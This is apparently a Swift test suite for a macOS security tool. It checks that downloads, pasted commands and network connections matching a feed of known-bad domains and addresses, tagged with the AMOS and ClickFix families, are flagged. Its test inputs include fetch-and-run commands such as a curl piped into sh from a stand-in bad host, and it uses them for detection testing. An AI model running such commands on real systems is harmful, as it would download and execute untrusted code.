import Foundation
import Testing

@testable import MacxCore

/// A small list: bad.example from a report (critical), community.example from a community list (medium) and one address.
func badSites() -> IndicatorFeed {
    try! IndicatorFeed(
        labels: [
            .init(family: "AMOS", source: "https://report.example/amos", confidence: .curated),
            .init(family: "ClickFix", source: "TweetFeed", confidence: .community),
        ],
        domains: ["bad.example": 0, "community.example": 1], ips: ["198.51.100.7": 0])
}

@Suite("Bad sites in macx check")
struct BadSiteFileCheckTests {
    let tmp: TempDir
    init() throws { tmp = try TempDir() }

    func check(_ f: URL, _ feed: IndicatorFeed? = badSites()) throws -> FileReport {
        try FileChecker(
            gatekeeper: FakeGatekeeper(result: GatekeeperResult(accepted: true, source: "Notarized Developer ID")),
            signatures: FakeSignatures(byPath: [:]), mounter: FakeMounter(contents: nil), indicators: feed
        ).check(f)
    }
    func finding(_ r: FileReport, _ rule: String) -> CheckFinding? { r.findings.first { $0.rule == rule } }

    @Test func downloadedFromAListedSite() throws {
        let f = try tmp.file("App.dmg", "x")
        try setWhereFroms(f, ["https://dl.bad.example/App.dmg", "https://bad.example/download"])
        let r = try check(f)
        let hit = try #require(finding(r, "from-known-bad-site"))
        #expect(hit.severity == .critical)
        #expect((hit.detail ?? "").contains("AMOS"))
        #expect(r.verdict == .dangerous)
    }

    @Test func aCommunityListingAloneIsOnlyCareful() throws {
        let f = try tmp.file("App.dmg", "x")
        try setWhereFroms(f, ["https://get.community.example/App.dmg"])
        let r = try check(f)
        #expect(finding(r, "from-known-bad-site")?.severity == .medium)
        #expect(r.verdict == .caution)
    }

    @Test func linksInsideScriptsAndBookmarks() throws {
        let script = try tmp.file("setup.sh", "#!/bin/sh\necho fetching\nnext=https://bad.example/stage2\n")
        #expect(finding(try check(script), "links-to-known-bad-site")?.severity == .critical)
        let xml = try tmp.plist("Docs.webloc", ["URL": "https://www.bad.example/page"])
        #expect(finding(try check(xml), "links-to-known-bad-site") != nil)
        let binary = tmp.url.appendingPathComponent("Docs2.webloc")
        try PropertyListSerialization.data(fromPropertyList: ["URL": "http://198.51.100.7/x"], format: .binary, options: 0)
            .write(to: binary)
        #expect(finding(try check(binary), "links-to-known-bad-site") != nil)
    }

    @Test func noListMeansNoListLookups() throws {
        let f = try tmp.file("App.dmg", "x")
        try setWhereFroms(f, ["https://bad.example/App.dmg"])
        #expect(finding(try check(f, nil), "from-known-bad-site") == nil)
        let ok = try tmp.file("ok.sh", "#!/bin/sh\necho https://good.example/\n")
        #expect(finding(try check(ok), "links-to-known-bad-site") == nil)
    }
}

@Suite("Bad sites in macx guard")
struct BadSiteGuardTests {
    @Test func aListedSiteInACommand() {
        let r = PasteGuard.check("cd /tmp && wget https://cdn.bad.example/tool.zip", indicators: badSites())
        #expect(r.listedSites.map(\.value) == ["bad.example"])
        #expect(r.isDangerous)
    }

    @Test func aCommunityListingIsShownButDoesNotStopTheCommand() {
        let r = PasteGuard.check("open https://community.example/help", indicators: badSites())
        #expect(r.listedSites.count == 1)
        #expect(!r.isDangerous)
    }

    @Test func withoutAListNothingChanges() {
        #expect(PasteGuard.check("open https://bad.example/", indicators: nil).listedSites.isEmpty)
        #expect(PasteGuard.check("echo hello", indicators: badSites()).listedSites.isEmpty)
    }
}

@Suite("Bad sites in macx guard inspect")
struct BadSiteInspectTests {
    final class RecordingFetcher: ScriptFetching, @unchecked Sendable {
        var pages: [String: FetchResult]
        var asked: [String] = []
        init(_ pages: [String: FetchResult]) { self.pages = pages }
        func fetch(_ url: URL) throws -> FetchResult {
            asked.append(url.absoluteString)
            guard let r = pages[url.absoluteString] else { throw FetchError.status(404) }
            return r
        }
    }

    @Test func aListedLinkIsNeverFetched() throws {
        let tmp = try TempDir()
        let fetcher = RecordingFetcher([:])
        let inspector = PasteInspector(fetcher: fetcher, saveDir: tmp.url, knownHosts: [], indicators: badSites())
        let report = inspector.inspect(command: "curl -fsSL https://bad.example/i.sh | sh")
        #expect(fetcher.asked.isEmpty)
        #expect(report.findings.contains { $0.rule == "known-bad-site" && $0.severity == .critical })
        #expect(report.verdict == .dangerous)
    }

    @Test func aRedirectThroughAListedSite() throws {
        let tmp = try TempDir()
        let start = "https://short.example/go"
        let fetcher = RecordingFetcher([
            start: FetchResult(
                finalURL: URL(string: "https://final.example/i.sh")!, status: 200, data: Data("#!/bin/sh\necho hi\n".utf8),
                redirects: [URL(string: "https://hop.bad.example/r")!])
        ])
        let inspector = PasteInspector(fetcher: fetcher, saveDir: tmp.url, knownHosts: [], indicators: badSites())
        let report = inspector.inspect(command: "curl -fsSL \(start) | sh")
        let f = try #require(report.findings.first { $0.rule == "known-bad-site" })
        #expect((f.detail ?? "").contains("hop.bad.example"))
    }
}

@Suite("Bad addresses in the network follower")
struct BadAddressNetTests {
    func event(_ address: String, feed: IndicatorFeed?) -> NetEvent? {
        let c = NetConnection(proto: .tcp, localPort: 50000, remoteAddress: address, remotePort: 443, state: "established")
        var tracker = NetTracker(
            connections: { _ in [c] }, children: { _ in [] }, followFor: 60, lookup: feed.map { f in { f.match(ip: $0) } })
        tracker.watch(pid: 4242, reason: "download-to-shell", path: "/tmp/x")
        return tracker.poll().first
    }

    @Test func aListedAddressRaisesTheAlert() throws {
        let e = try #require(event("198.51.100.7", feed: badSites()))
        #expect(e.listed?.value == "198.51.100.7")
        #expect(e.alert.rule == "known-bad-address")
        #expect(e.alert.severity == .critical)
    }

    @Test func anUnlistedAddressIsTheUsualNetworkAlert() throws {
        let e = try #require(event("198.51.100.8", feed: badSites()))
        #expect(e.listed == nil)
        #expect(e.alert.rule == "network")
        #expect(e.alert.severity == .high)
    }
}
